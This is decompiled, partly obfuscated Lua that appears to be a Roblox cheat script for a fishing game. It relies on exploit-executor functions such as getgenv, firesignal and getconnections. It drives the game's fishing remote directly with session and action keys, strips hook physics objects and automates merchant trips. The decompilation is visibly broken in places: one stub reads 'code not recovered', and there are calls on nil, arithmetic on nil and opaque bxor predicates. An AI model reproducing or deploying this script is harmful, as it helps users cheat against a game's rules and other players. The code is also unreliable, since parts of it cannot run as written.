		local r2_1 = upv1:FindFirstChild("PlayerGui")
		if not r2_1 then
			r2_1 = upv2
			if not r2_1 then
				return nil
			end
		end
		local r10 = r2_1:FindFirstChild("MerchentShop", true)
		if not r10 then
			r10 = r2_1:FindFirstChild("MerchantShop", true)
			if not r10 then
				r10 = r2_1:FindFirstChild("MerchentShop")
				if not r10 then
					return (r2_1:FindFirstChild("MerchantShop"))
				end
			end
		end
		return r10
	end
end)(r22, r135)
local r159_2 = function(...)
	if r20 then
		if r20:IsA("ScreenGui") then
			if r20.Enabled then
				local r2 = r20:FindFirstChild("Main")
				if r2 then
					if r2:IsA("GuiObject") then
						return r2.Visible
					end
				else
					r2 = r20:FindFirstChildWhichIsA("GuiObject")
					if r2 and r2:IsA("GuiObject") then
						return r2.Visible
					end
				end
				return true
			end
			return false
		end
		if r20:IsA("GuiObject") then
			return r20.Visible
		end
		return true
	end
	return false
end
local r170_1 = function(...)
	r156(r29)
	error("code not recovered")
end
getgenv().FacedMerchantCam = false
getgenv().ReadyToGo = false
getgenv().IsFishing = false
local r171_1 = (function(upv2, upv3)
	return function(r13)
		local r34
		if game.PlaceId ~= 7465136166 then
			r34 = -2.675
		else
			r34 = -62.32
		end
		pcall(function()
			if workspace:FindFirstChild("Env") and workspace.Env:FindFirstChild("WaterStuff") and workspace.Env.WaterStuff:FindFirstChild("Falls") then
				r34 = workspace.Env.WaterStuff.Falls.Position.Y
				return
			end
		end)
		if r13 then
			local position = r13.Position
			local r2 = Vector3.new(r13.CFrame.LookVector.X, 0, r13.CFrame.LookVector.Z)
			local r31
			if r2.Magnitude > 0.001 then
				r31 = r2.Unit
			else
				r31 = Vector3.new(0, 0, -1)
			end
			local r33 = RaycastParams.new()
			r33.FilterDescendantsInstances = { game.Players.LocalPlayer.Character or upv2 }
			r33.FilterType = Enum.RaycastFilterType.Exclude
			local r26_1 = {}
			local r15 = -60
			r26_1[1] = 0
			r26_1[2] = 15
			r26_1[3] = -15
			r26_1[4] = 30
			r26_1[5] = -30
			r26_1[6] = 45
			r26_1[7] = -45
			r26_1[8] = 60
			r26_1[9] = r15
			r26_1[10] = 75
			r26_1[11] = -75
			r26_1[12] = 90
			r26_1[13] = -90
			r26_1[14] = 120
			r26_1[15] = -120
			r26_1[16] = 150
			r26_1[17] = -150
			r26_1[18] = 180
			local r19 = math.huge
			local r2_3, r3_2, r4 = ipairs({ 35, 45, 25, 55, 65 })
			local r18 = nil
			local r13_2
			for _, r4_1 in r2_3, r3_2, r4 do
				local r5, r6, r7 = ipairs(r26_1)
				local loopExit = nil
				for _, r7_1 in r5, r6, r7 do
					local r8 = math.rad(r7_1)
					local r10 = math.cos(r8)
					local r8_1 = math.sin(r8)
					local r20 = position + Vector3.new(r31.X * r10 - r31.Z * r8_1, 0, r31.X * r8_1 + r31.Z * r10).Unit * r4_1
					local r11 = math.max
					local z = r20.Z
					local r9 = Vector3.new(r20.X, r11(position.Y + 15, r34 + 25), z)
					local r13_1 = workspace:Raycast(r9, Vector3.new(0, -(r9.Y - r34 - 5), 0), r33)
					local function updateClosestSpot()
						r13_2 = math.abs(r7_1) + math.abs(r4_1 - 35)
						if not (r13_2 < r19) then return end
						r18 = Vector3.new(r20.X, r34, r20.Z)
						if r7_1 ~= 0 then
							r19 = r13_2
						elseif r4_1 ~= 35 then
							r19 = r13_2
						else
							loopExit = 1
							return 1
						end
					end
					if r13_1 then
						if r13_1.Instance then
							local y = r13_1.Position.Y
							local instance = r13_1.Instance
							local r8_4 = instance.CollisionGroup:match("Barrier") ~= nil
							local r11_1 = upv3(instance)
							if instance.Transparency == 1 and not r11_1 then
								if updateClosestSpot() == 1 then
									break
								end
							elseif r8_4 then
								if updateClosestSpot() == 1 then
									break
								end
							elseif instance.CanCollide then
								if y < r34 + 0.3 and updateClosestSpot() == 1 then
									break
								end
							else
								if updateClosestSpot() == 1 then
									break
								end
							end
						elseif true then
							if updateClosestSpot() == 1 then
								break
							end
						end
					elseif true then
						if updateClosestSpot() == 1 then
							break
						end
					end
				end
				if loopExit == 1 then
					r19 = r13_2
				end
				if r18 and r19 < 20 then
					break
				end
			end
			if r18 then
				return r18
			end
			return Vector3.new(position.X + r31.X * 35, r34, position.Z + r31.Z * 35)
		end
		if game.PlaceId == 7465136166 then
			local r26 = Vector3.new(9257.1982421875, -62.320968627929688, 7548.8017578125)
			if r26 then
				return r26
			end
		end
		return (Vector3.new(-1331.4208984375, -2.6750004291534424, -4945.93359375))
	end
end)(r23, r84)
getgenv().ReleaseFishingHook = function(...)
	local r2 = false
	pcall(function()
		local Effects = workspace:FindFirstChild("Effects")
		if not (Effects) then return end
		local s14_1 = Effects:FindFirstChild(r22.Name .. "'s hook")
		if not (s14_1) then return end
		local s2_1, s3, s4 = ipairs(s14_1:GetDescendants())
		local gen60 = __astra_forgen(s2_1, s3, s4)
		for _, _, s4_1 in gen60 do
			local loopExit = nil
			while true do
				if not (s4_1:IsA("BodyPosition")) then
					if s4_1:IsA("BodyGyro") then
						s4_1:Destroy()
						r2 = true
						local ok6, v6_2, v6_3 = gen60()
						if ok6 then
							s4_1 = v6_3
							continue
						end
						loopExit = 3
						break
					end
					if s4_1:IsA("BodyVelocity") then
						s4_1:Destroy()
						r2 = true
						local ok5, v5_2, v5_3 = gen60()
						if ok5 then
							s4_1 = v5_3
							continue
						end
						loopExit = 2
						break
					end
					if s4_1:IsA("AlignPosition") then
						s4_1:Destroy()
						r2 = true
						local ok4, v4_2, v4_3 = gen60()
						if ok4 then
							s4_1 = v4_3
							continue
						end
						loopExit = 1
						break
					end
					break
				end
				s4_1:Destroy()
				r2 = true
				local ok7, v7_2, v7_3 = gen60()
				if not (ok7) then
					loopExit = 3
					break
				end
				s4_1 = v7_3
			end
			if (loopExit == 1) or (loopExit == 2) or (loopExit == 3) then
				break
			end
		end
		if s14_1:IsA("BasePart") then
			local s6, s7, s8 = ipairs(s14_1:GetChildren())
			local gen61 = __astra_forgen(s6, s7, s8)
			for _, _, s8_1 in gen61 do
				while true do
					if (not s8_1:IsA("BodyPosition")) and (not s8_1:IsA("BodyGyro")) then
						if s8_1:IsA("BodyVelocity") then
							s8_1:Destroy()
							r2 = true
							local ok3, v3_2, v3_3 = gen61()
							if ok3 then
								s8_1 = v3_3
								continue
							end
							s14_1.AssemblyLinearVelocity = Vector3.zero
							return
						end
						if s8_1:IsA("AlignPosition") then
							s8_1:Destroy()
							r2 = true
							local ok2, v2_2, v2_3 = gen61()
							if ok2 then
								s8_1 = v2_3
								continue
							end
							s14_1.AssemblyLinearVelocity = Vector3.zero
							return
						end
						break
					end
					s8_1:Destroy()
					r2 = true
					local ok1, v1_2, v1_3 = gen61()
					if ok1 then
						s8_1 = v1_3
						continue
					end
					s14_1.AssemblyLinearVelocity = Vector3.zero
					return
				end
			end
			s14_1.AssemblyLinearVelocity = Vector3.zero
			return
		end
		return
	end)
	if r2 then
		getgenv().HooksReleased = (getgenv().HooksReleased or 0) + 1
		return r2
	end
	return r2
end
local keyTag = function(...)
	if type(r4) ~= "string" then
		return "none"
	end
	return string.sub(r4, 1, 8)
end
getgenv().keyTag = keyTag
local describeReply = function(...)
	if type(r5) ~= "table" then
		return nil, nil
	end
	local r2_1 = { "Accepted=" .. tostring(r5.Accepted) }
	if r5.Reason then
		table.insert(r2_1, "Reason=" .. tostring(r5.Reason))
	end
	if r5.Message then
		table.insert(r2_1, "Message=" .. tostring(r5.Message))
	end
	if r5.ActionKey then
		table.insert(r2_1, "gave a new ActionKey")
	end
	return table.concat(r2_1, ", ")
end
getgenv().describeReply = describeReply
local r174 = (function(upv1)
	return function(r22, r23, r24)
		local r2
		pcall(function()
			if not (upv1:FindFirstChild("Fishing")) then return end
			local remotes = upv1.Fishing:FindFirstChild("Remotes")
			if remotes then
				local action = remotes:FindFirstChild("Action")
				if action then
					r2 = action:InvokeServer({ Action = r22, SessionKey = r23, ActionKey = r24 })
					return
				end
			end
			return
		end)
		return r2
	end
end)(r130)
getgenv().fishingAction = r174
local endFishingSession = function(...)
	getgenv().IsFishing = false
	getgenv().FishingBusy = false
	getgenv().ReleaseFishingHook()
	local CurrentFishingSessionKey = getgenv().CurrentFishingSessionKey
	local r15 = getgenv().CurrentFishingActionKey
	local r2_3, r3_1, r4_2, r4_3, r5
	if CurrentFishingSessionKey then
		local genv_2 = getgenv()
		genv_2.FishingSessionsClosed = (getgenv().FishingSessionsClosed or 0) + 1
		getgenv().LastFishingSessionKey = CurrentFishingSessionKey
		getgenv().LastFishingActionKey = r15
		r2_3, r3_1, r4_2 = ipairs({ "Reel", "HookReturning", "Cancel" })
		local gen44 = __astra_forgen(r2_3, r3_1, r4_2)
		local ok5, v5_2, v5_3 = gen44()
		if ok5 then
			r4_3 = v5_3
			while true do
				r5 = r174(r4_3, CurrentFishingSessionKey, r15)
				if type(r5) == "table" then
					r15 = r5.ActionKey or r15
				end
				task.wait(0.05)
				local ok4, v4_2, v4_3 = gen44()
				if ok4 then
					r4_3 = v4_3
					continue
				end
				break
			end
		end
		getgenv().LastFishingActionKey = r15
	elseif r15 then
		getgenv().FishingSessionsClosed = (getgenv().FishingSessionsClosed or 0) + 1
		getgenv().LastFishingSessionKey = CurrentFishingSessionKey
		getgenv().LastFishingActionKey = r15
		r2_3, r3_1, r4_2 = ipairs({ "Reel", "HookReturning", "Cancel" })
		local gen45 = __astra_forgen(r2_3, r3_1, r4_2)
		local ok3, v3_2, v3_3 = gen45()
		if ok3 then
			r4_3 = v3_3
			while true do
				r5 = r174(r4_3, CurrentFishingSessionKey, r15)
				if type(r5) == "table" then
					r15 = r5.ActionKey or r15
				end
				task.wait(0.05)
				local ok4, v4_2, v4_3 = gen45()
				if ok4 then
					r4_3 = v4_3
					continue
				end
				break
			end
		end
		getgenv().LastFishingActionKey = r15
	end
	getgenv().FishingReeled = false
	getgenv().CurrentFishingSessionKey = nil
	getgenv().CurrentFishingActionKey = nil
	local Character = r22.Character
	if not Character then
		return
	end
	local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
	if not HumanoidRootPart then
		return
	end
	local r5_1, r6, r7 = ipairs({ "Medium", "Large", "Small", "Giant" })
	local gen46 = __astra_forgen(r5_1, r6, r7)
	for _, _, r7_1 in gen46 do
		while true do
			local r8_2 = HumanoidRootPart:FindFirstChild(r7_1)
			if r8_2 then
				r8_2:Destroy()
				local ok1, v1_2, v1_3 = gen46()
				if ok1 then
					r7_1 = v1_3
					continue
				end
				return
			end
			break
		end
	end
	return
end
getgenv().EndFishingSession = endFishingSession
local r176 = (function(endFishingSession, upv2)
	return function(...)
		endFishingSession()
		local character = upv2.Character
		if not (character) then return end
		local humanoid = character:FindFirstChild("Humanoid")
		if humanoid then
			pcall(function()
				humanoid:UnequipTools()
			end)
			return
		end
	end
end)(endFishingSession, r22)
getgenv().StopFishingSession = r176
getgenv().ForceClearFishingSession = function(...)
	do
		local r67, r174
		local function fnR2921(...)
			if bit32.bxor(r174, 420937217) == 435320266 then
				r174 = bit32.bxor(r174, 1262028639)
			end
			r67:UnequipTools()
		end
	end
	local genv = getgenv()
	local ForcedClears = getgenv().ForcedClears
	local r11, r15, r9, r8, r2_4, r3_2, r4_1, r4_2, r5, Character2, humanoid, r5_3, Character, humanoid2, r5_1
	local function findHumanoid2()
		humanoid = Character2:FindFirstChild("Humanoid")
		if humanoid then
			r5_3 = function()
				humanoid:UnequipTools()
			end
			pcall(r5_3)
		end
	end
	local function updateLastFishingActionKey()
		getgenv().LastFishingActionKey = r15
		Character = r22.Character
		if Character then
			humanoid2 = Character:FindFirstChild("Humanoid")
			if humanoid2 then
				r5_1 = function()
					humanoid2:UnequipTools()
				end
				pcall(r5_1)
			end
		end
	end
	if ForcedClears then
		genv.ForcedClears = ForcedClears + 1
		getgenv().ReleaseFishingHook()
		r11 = getgenv().CurrentFishingSessionKey
		if r11 then
			r15 = getgenv().CurrentFishingActionKey
			if r15 then
				r9 = ipairs
				r8 = {}
				r8[1] = "Landed"
				r8[2] = "Reel"
				r8[3] = "HookReturning"
				r8[4] = "Cancel"
				r2_4, r3_2, r4_1 = r9(r8)
				local gen47 = __astra_forgen(r2_4, r3_2, r4_1)
				local ok20, v20_2, v20_3 = gen47()
				if ok20 then
					r4_2 = v20_3
					while true do
						r5 = r174(r4_2, r11, r15)
						if type(r5) == "table" then
							r15 = r5.ActionKey or r15
						end
						task.wait(0.05)
						local ok19, v19_2, v19_3 = gen47()
						if ok19 then
							r4_2 = v19_3
							continue
						end
						break
					end
					getgenv().LastFishingActionKey = r15
					Character2 = r22.Character
					if Character2 then
						findHumanoid2()
					end
				else
					updateLastFishingActionKey()
				end
			else
				r15 = getgenv().LastFishingActionKey
				r9 = ipairs
				r8 = {}
				r8[1] = "Landed"
				r8[2] = "Reel"
				r8[3] = "HookReturning"
				r8[4] = "Cancel"
				r2_4, r3_2, r4_1 = r9(r8)
				local gen48 = __astra_forgen(r2_4, r3_2, r4_1)
				local ok18, v18_2, v18_3 = gen48()
				if ok18 then
					r4_2 = v18_3
					while true do
						r5 = r174(r4_2, r11, r15)
						if type(r5) == "table" then
							r15 = r5.ActionKey or r15
						end
						task.wait(0.05)
						local ok19, v19_2, v19_3 = gen48()
						if ok19 then
							r4_2 = v19_3
							continue
						end
						break
					end
					getgenv().LastFishingActionKey = r15
					Character2 = r22.Character
					if Character2 then
						findHumanoid2()
					end
				else
					updateLastFishingActionKey()
				end
			end
		else
			r11 = getgenv().LastFishingSessionKey
			r15 = getgenv().CurrentFishingActionKey
			local Character3, Humanoid, r5_2
			local function unequipCharacterTools()
				Character3 = r22.Character
				if not (Character3) then return end
				Humanoid = Character3:FindFirstChild("Humanoid")
				if Humanoid then
					r5_2 = function()
						Humanoid:UnequipTools()
					end
					pcall(r5_2)
				end
			end
			if r15 then
				if r11 then
					r9 = ipairs
					r8 = {}
					r8[1] = "Landed"
					r8[2] = "Reel"
					r8[3] = "HookReturning"
					r8[4] = "Cancel"
					r2_4, r3_2, r4_1 = r9(r8)
					local gen49 = __astra_forgen(r2_4, r3_2, r4_1)
					local ok16, v16_2, v16_3 = gen49()
					if ok16 then
						r4_2 = v16_3
						while true do
							r5 = r174(r4_2, r11, r15)
							if type(r5) == "table" then
								r15 = r5.ActionKey or r15
							end
							task.wait(0.05)
							local ok19, v19_2, v19_3 = gen49()
							if ok19 then
								r4_2 = v19_3
								continue
							end
							break
						end
						getgenv().LastFishingActionKey = r15
						Character2 = r22.Character
						if Character2 then
							findHumanoid2()
						end
					else
						updateLastFishingActionKey()
					end
				elseif r15 then
					r9 = ipairs
					r8 = {}
					r8[1] = "Landed"
					r8[2] = "Reel"
					r8[3] = "HookReturning"
					r8[4] = "Cancel"
					r2_4, r3_2, r4_1 = r9(r8)
					local gen50 = __astra_forgen(r2_4, r3_2, r4_1)
					local ok14, v14_2, v14_3 = gen50()
					if ok14 then
						r4_2 = v14_3
						while true do
							r5 = r174(r4_2, r11, r15)
							if type(r5) == "table" then
								r15 = r5.ActionKey or r15
							end
							task.wait(0.05)
							local ok19, v19_2, v19_3 = gen50()
							if ok19 then
								r4_2 = v19_3
								continue
							end
							break
						end
						getgenv().LastFishingActionKey = r15
						Character2 = r22.Character
						if Character2 then
							findHumanoid2()
						end
					else
						updateLastFishingActionKey()
					end
				else
					unequipCharacterTools()
				end
			else
				r15 = getgenv().LastFishingActionKey
				if r11 then
					r9 = ipairs
					r8 = {}
					r8[1] = "Landed"
					r8[2] = "Reel"
					r8[3] = "HookReturning"
					r8[4] = "Cancel"
					r2_4, r3_2, r4_1 = r9(r8)
					local gen51 = __astra_forgen(r2_4, r3_2, r4_1)
					local ok12, v12_2, v12_3 = gen51()
					if ok12 then
						r4_2 = v12_3
						while true do
							r5 = r174(r4_2, r11, r15)
							if type(r5) == "table" then
								r15 = r5.ActionKey or r15
							end
							task.wait(0.05)
							local ok19, v19_2, v19_3 = gen51()
							if ok19 then
								r4_2 = v19_3
								continue
							end
							break
						end
						getgenv().LastFishingActionKey = r15
						Character2 = r22.Character
						if Character2 then
							findHumanoid2()
						end
					else
						updateLastFishingActionKey()
					end
				elseif r15 then
					r9 = ipairs
					r8 = {}
					r8[1] = "Landed"
					r8[2] = "Reel"
					r8[3] = "HookReturning"
					r8[4] = "Cancel"
					r2_4, r3_2, r4_1 = r9(r8)
					local gen52 = __astra_forgen(r2_4, r3_2, r4_1)
					local ok10, v10_2, v10_3 = gen52()
					if ok10 then
						r4_2 = v10_3
						while true do
							r5 = r174(r4_2, r11, r15)
							if type(r5) == "table" then
								r15 = r5.ActionKey or r15
							end
							task.wait(0.05)
							local ok19, v19_2, v19_3 = gen52()
							if ok19 then
								r4_2 = v19_3
								continue
							end
							break
						end
						getgenv().LastFishingActionKey = r15
						Character2 = r22.Character
						if Character2 then
							findHumanoid2()
						end
					else
						updateLastFishingActionKey()
					end
				else
					unequipCharacterTools()
				end
			end
		end
	else
		genv.ForcedClears = 0 + 1
		getgenv().ReleaseFishingHook()
		r11 = getgenv().CurrentFishingSessionKey
		if not r11 then
			r11 = getgenv().LastFishingSessionKey
		end
		r15 = getgenv().CurrentFishingActionKey
		local function findHumanoid3()
			Character = r22.Character
			if Character then
				humanoid2 = Character:FindFirstChild("Humanoid")
				if humanoid2 then
					r5_1 = function()
						humanoid2:UnequipTools()
					end
					pcall(r5_1)
				end
			end
		end
		if r15 then
			if r11 then
				r9 = ipairs
				r8 = {}
				r8[1] = "Landed"
				r8[2] = "Reel"
				r8[3] = "HookReturning"
				r8[4] = "Cancel"
				r2_4, r3_2, r4_1 = r9(r8)
				local gen53 = __astra_forgen(r2_4, r3_2, r4_1)
				local ok8, v8_2, v8_3 = gen53()
				if ok8 then
					r4_2 = v8_3
					while true do
						r5 = r174(r4_2, r11, r15)
						if type(r5) == "table" then
							r15 = r5.ActionKey or r15
						end
						task.wait(0.05)
						local ok19, v19_2, v19_3 = gen53()
						if ok19 then
							r4_2 = v19_3
							continue
						end
						break
					end
					getgenv().LastFishingActionKey = r15
					Character2 = r22.Character
					if Character2 then
						findHumanoid2()
					end
				else
					updateLastFishingActionKey()
				end
			elseif r15 then
				r9 = ipairs
				r8 = {}
				r8[1] = "Landed"
				r8[2] = "Reel"
				r8[3] = "HookReturning"
				r8[4] = "Cancel"
				r2_4, r3_2, r4_1 = r9(r8)
				local gen54 = __astra_forgen(r2_4, r3_2, r4_1)
				local ok6, v6_2, v6_3 = gen54()
				if ok6 then
					r4_2 = v6_3
					while true do
						r5 = r174(r4_2, r11, r15)
						if type(r5) == "table" then
							r15 = r5.ActionKey or r15
						end
						task.wait(0.05)
						local ok19, v19_2, v19_3 = gen54()
						if ok19 then
							r4_2 = v19_3
							continue
						end
						break
					end
					getgenv().LastFishingActionKey = r15
					Character2 = r22.Character
					if Character2 then
						findHumanoid2()
					end
				else
					updateLastFishingActionKey()
				end
			else
				findHumanoid3()
			end
		else
			r15 = getgenv().LastFishingActionKey
			if r11 then
				r9 = ipairs
				r8 = {}
				r8[1] = "Landed"
				r8[2] = "Reel"
				r8[3] = "HookReturning"
				r8[4] = "Cancel"
				r2_4, r3_2, r4_1 = r9(r8)
				local gen55 = __astra_forgen(r2_4, r3_2, r4_1)
				local ok4, v4_2, v4_3 = gen55()
				if ok4 then
					r4_2 = v4_3
					while true do
						r5 = r174(r4_2, r11, r15)
						if type(r5) == "table" then
							r15 = r5.ActionKey or r15
						end
						task.wait(0.05)
						local ok19, v19_2, v19_3 = gen55()
						if ok19 then
							r4_2 = v19_3
							continue
						end
						break
					end
					getgenv().LastFishingActionKey = r15
					Character2 = r22.Character
					if Character2 then
						findHumanoid2()
					end
				else
					updateLastFishingActionKey()
				end
			elseif r15 then
				r9 = ipairs
				r8 = {}
				r8[1] = "Landed"
				r8[2] = "Reel"
				r8[3] = "HookReturning"
				r8[4] = "Cancel"
				r2_4, r3_2, r4_1 = r9(r8)
				local gen56 = __astra_forgen(r2_4, r3_2, r4_1)
				local ok2, v2_2, v2_3 = gen56()
				if ok2 then
					r4_2 = v2_3
					while true do
						r5 = r174(r4_2, r11, r15)
						if type(r5) == "table" then
							r15 = r5.ActionKey or r15
						end
						task.wait(0.05)
						local ok1, v1_2, v1_3 = gen56()
						if ok1 then
							r4_2 = v1_3
							continue
						end
						break
					end
					getgenv().LastFishingActionKey = r15
					Character2 = r22.Character
					if Character2 then
						findHumanoid2()
					end
				else
					updateLastFishingActionKey()
				end
			else
				findHumanoid3()
			end
		end
	end
	getgenv().IsFishing = false
	getgenv().FishingBusy = false
	getgenv().FishingReeled = false
	getgenv().CurrentFishingSessionKey = nil
	getgenv().CurrentFishingActionKey = nil
end
local r2_351 = task.spawn
local r3_182 = (function(upv1, upv3, upv4, upv5, upv6, upv7, upv8, upv9, upv10, upv11, upv12, upv13, upv14, upv15, upv16, upv17, upv18, upv19, upv20, endFishingSession, upv22, upv23, upv24, describeReply, upv26)
	return function(...)
		local state = 1
		local r1, r3, r1_1, character, r3_1, r7_2, r4, r7_6, r5_4, r3_4, hUD, main, peli, textLabel, r3_8, r3_11, r4_15, r5_7, r5_10, r5_13, r4_23, nPCs, r5_15, r3_36, r5_18, r9_5, r12_1, r22_2, r8_3, r5_21, r7_12, r3_49, r3_45, r10_13, r17_4, r18_2, r3_50, r9_7, r3_52, r4_29, r5_23, stateC152, stateT152, stateF152, r4_30, r7_13, r8_5, r9_8, stateC156, stateT156, stateF156, r5_5, humanoidRootPart, r4_10, rodShopRange, buyableItems, r1_2, r3_13, r4_17, character2, r20_2, r21_1, r3_16, r5_11, r9_4, action, r25_1, r3_35, r5_17, r1_3, r3_40, fishingSpotCF, r3_43, r4_25, sessionKey, actionKey2, r12, r15, r26_1, r30_1, r31_1, r32_6, medium, r3_24, r4_21, r3_29, fishingCastMaxLife, r36_1, r37_1, r38_1, medium2, r3_33, r5_16, action2, r41_1, r41_3, r42_1, r43_1, r44_1, r3_48, r44_3, r9_9, r5_26, r3_2
		while true do
			local function fab_4()
				return function()
					local s13 = getconnections
					if not (r22_2) then return end
					local s7 = r22_2:FindFirstChild("Close", true)
					if not s7 then
						s7 = r22_2:FindFirstChild("CloseButton", true)
						if not s7 then
							s7 = r22_2:FindFirstChild("X", true)
							if not s7 then
								return
							end
						end
					end
					local s3_1 = firesignal
					pcall(s3_1, s7.Activated)
					pcall(s3_1, s7.MouseButton1Click)
					for _, s5_1 in ipairs({ s7.Activated, s7.MouseButton1Click, s7.MouseButton1Down }) do
						pcall(function()
							for _, t4_1 in ipairs(s13(s5_1)) do
								t4_1:Fire()
							end
						end)
					end
					return
				end
			end
			local function chooseNextState15()
				if r5_7 or getgenv().CraftingTrip then
					r5_7 = r5_7
					state = 72
				else
					r5_7 = r5_7
					state = 71
				end
			end
			local function chooseNextState16()
				if r4_15 or getgenv().CraftingTrip then
					r5_7 = r4_15
					state = 72
				else
					r5_7 = r4_15
					state = 71
				end
			end
			local function updateCurrentFishingActionKey()
				if r26_1.Accepted == true then
					r12 = true
				end
				if r26_1.ActionKey then
					actionKey2 = r26_1.ActionKey
					local actionKey = r26_1.ActionKey
					getgenv().CurrentFishingActionKey = actionKey
				end
			end
			local function findHumanoidRootPart3()
				humanoidRootPart = upv3.Character:FindFirstChild("HumanoidRootPart")
				if humanoidRootPart then
					r4_10 = (humanoidRootPart.Position - upv17.Position).Magnitude
					if not (r4_10) then
						r4_10 = math.huge
					end
				else
					r4_10 = math.huge
				end
			end
			local function chooseNextState17()
				buyableItems = workspace:WaitForChild("BuyableItems", 5)
				if buyableItems and buyableItems:WaitForChild("Fishing Rod", 5) then
					local r4_19 = pcall
					local r8_1 = (nil )(table.pack(nil, r3, r7))
					r7_6 = 194108138
					r4_19(r8_1)
				end
				state = 195
			end
			local function chooseNextState18()
				medium = r20_2:FindFirstChild("Medium")
				r30_1 = r20_2:FindFirstChild("Large")
				r31_1 = r20_2:FindFirstChild("Small")
				r32_6 = r20_2:FindFirstChild("Giant")
				if medium then
					if medium:IsA("Sound") then
						r12 = true
						state = 311
					else
						state = 296
					end
				else
					state = 296
				end
			end
			local function updateLastAcceptedGoal()
				getgenv().LastAcceptedGoal = r9_4
				r1_3 = r1_2 + nil
				getgenv().IsFishing = true
				getgenv().FishingReeled = false
				getgenv().FishingCastAt = tick()
				getgenv().LastCastAt = tick()
				getgenv().ThrowsAccepted = (getgenv().ThrowsAccepted or 0) + 1
				getgenv().ThrowRefusedStreak = 0
				getgenv().FishingBlockReason = "cast is out"
				r1_2 = r1_3 - 76742554
				if character2 then
					state = 319
				else
					r1 = r1_2 - 264727034
					state = 2
				end
			end
			local function runTweenToFishing()
				if upv19() and not getgenv().RodTravelHold and not upv20() then
					task.wait(1)
					r1 = r1_1 - 76742554
					state = 2
				else
					task.wait(0.15)
					r1_2 = r1_1 + nil
					if getgenv().AlreadyTweenFishing then
						state = 238
					else
						if getgenv().CraftingTrip then
							r1 = r1_2 - 264727034
							state = 2
						else
							TweenToFishing()
							state = 204
						end
					end
				end
			end
			local function chooseNextState19()
				if getgenv().AutoMerchant and r4_23.Parent then
					r5_21 = upv3.Character
					if r5_21 then
						r5_21 = upv3.Character:FindFirstChild("HumanoidRootPart")
					end
					r7_12 = r4_23:FindFirstChild("HumanoidRootPart")
					if not (r7_12) then
						r7_12 = r4_23.PrimaryPart
						if not (r7_12) then
							r7_12 = r4_23:FindFirstChildWhichIsA("BasePart")
						end
					end
					if r5_21 and r7_12 then
						state = 125
					else
						state = 141
					end
				else
					state = 141
				end
			end
			local function chooseNextState20()
				hUD = upv6:FindFirstChild("HUD")
				if hUD then
					main = hUD:FindFirstChild("Main")
					if main then
						peli = main:FindFirstChild("Peli")
						if peli then
							textLabel = peli:FindFirstChild("TextLabel")
							if textLabel then
								r3_8 = textLabel.Text:gsub("[^%d]", "")
								if r3_8 then
									r7_6 = tonumber(r3_8) or 0
									r3_11 = upv7:FindFirstChild("CompassGuider")
									if r3_11 then
										r3_11 = upv7.CompassGuider:FindFirstChild("Traveling Merchant")
									end
									if r7_6 > 0 then
										if r5_4 then
											if r5_4.Visible == true then
												if r3_11 and upv8() then
													if getgenv().CraftingTrip then
														r1 = r1_1 - 76742554
														state = 2
													else
														upv9()
														r4_15 = false
														task.wait(0.2)
														if upv7:FindFirstChild("CompassGuider") then
															if not (upv7.CompassGuider:FindFirstChild("Traveling Merchant")) then
																r4_15 = true
															end
														else
															r4_15 = true
														end
														local autoMerchant = getgenv().AutoMerchant
														r5_7 = not autoMerchant
														if autoMerchant then
															if r4_15 or getgenv().CraftingTrip then
																r5_7 = r4_15
																state = 72
															else
																r5_7 = r4_15
																state = 71
															end
														else
															if r5_7 or getgenv().CraftingTrip then
																r5_7 = r5_7
																state = 72
															else
																r5_7 = r5_7
																state = 71
															end
														end
													end
												else
													state = 166
												end
											else
												state = 166
											end
										else
											state = 166
										end
									else
										state = 166
									end
								else
									state = 52
								end
							else
								state = 52
							end
						else
							state = 52
						end
					else
						state = 52
					end
				else
					state = 52
				end
			end
			local function updateAlreadyTweenFishing3()
				local autoMerchant = getgenv().AutoMerchant
				r5_10 = not autoMerchant
				if autoMerchant then
					if r4_15 or getgenv().CraftingTrip then
						r5_10 = r4_15
						getgenv().AlreadyTweenFishing = false
						r1 = r1_1 - 76742554
						state = 2
					else
						r5_10 = r4_15
						r5_13 = tick()
						r4_23 = nil
						nPCs = workspace:FindFirstChild("NPCs")
						if nPCs then
							r4_23 = nPCs:FindFirstChild("Traveling Merchant")
							if not (r4_23) then
								r4_23 = nPCs:FindFirstChild("Travelling Merchant")
								if not (r4_23) then
									r4_23 = workspace:FindFirstChild("Traveling Merchant")
									if not (r4_23) then
										r4_23 = workspace:FindFirstChild("Travelling Merchant")
									end
								end
							end
						else
							if not (r4_23) then
								r4_23 = workspace:FindFirstChild("Traveling Merchant")
								if not (r4_23) then
									r4_23 = workspace:FindFirstChild("Travelling Merchant")
								end
							end
						end
						while true do
							task.wait(0.1)
							if tick() - r5_13 > 12 then
								getgenv().timeout = true
								break
							else
								if r4_23 then
									break
								else
									if not getgenv().AutoMerchant then
										break
									else
										nPCs = workspace:FindFirstChild("NPCs")
										if nPCs then
											r4_23 = nPCs:FindFirstChild("Traveling Merchant")
											if not (r4_23) then
												r4_23 = nPCs:FindFirstChild("Travelling Merchant")
												if not (r4_23) then
													r4_23 = workspace:FindFirstChild("Traveling Merchant")
													if not (r4_23) then
														r4_23 = workspace:FindFirstChild("Travelling Merchant")
													end
												end
											end
										else
											if not (r4_23) then
												r4_23 = workspace:FindFirstChild("Traveling Merchant")
												if not (r4_23) then
													r4_23 = workspace:FindFirstChild("Travelling Merchant")
												end
											end
										end
										continue
									end
								end
							end
						end
						state = 89
					end
				else
					if r5_10 or getgenv().CraftingTrip then
						r5_10 = r5_10
						getgenv().AlreadyTweenFishing = false
						r1 = r1_1 - 76742554
						state = 2
					else
						r5_10 = r5_10
						r5_13 = tick()
						r4_23 = nil
						nPCs = workspace:FindFirstChild("NPCs")
						if nPCs then
							r4_23 = nPCs:FindFirstChild("Traveling Merchant")
							if not (r4_23) then
								r4_23 = nPCs:FindFirstChild("Travelling Merchant")
								if not (r4_23) then
									r4_23 = workspace:FindFirstChild("Traveling Merchant")
									if not (r4_23) then
										r4_23 = workspace:FindFirstChild("Travelling Merchant")
									end
								end
							end
						else
							if not (r4_23) then
								r4_23 = workspace:FindFirstChild("Traveling Merchant")
								if not (r4_23) then
									r4_23 = workspace:FindFirstChild("Travelling Merchant")
								end
							end
						end
						while true do
							task.wait(0.1)
							if tick() - r5_13 > 12 then
								getgenv().timeout = true
								break
							else
								if r4_23 then
									break
								else
									if not getgenv().AutoMerchant then
										break
									else
										nPCs = workspace:FindFirstChild("NPCs")
										if nPCs then
											r4_23 = nPCs:FindFirstChild("Traveling Merchant")
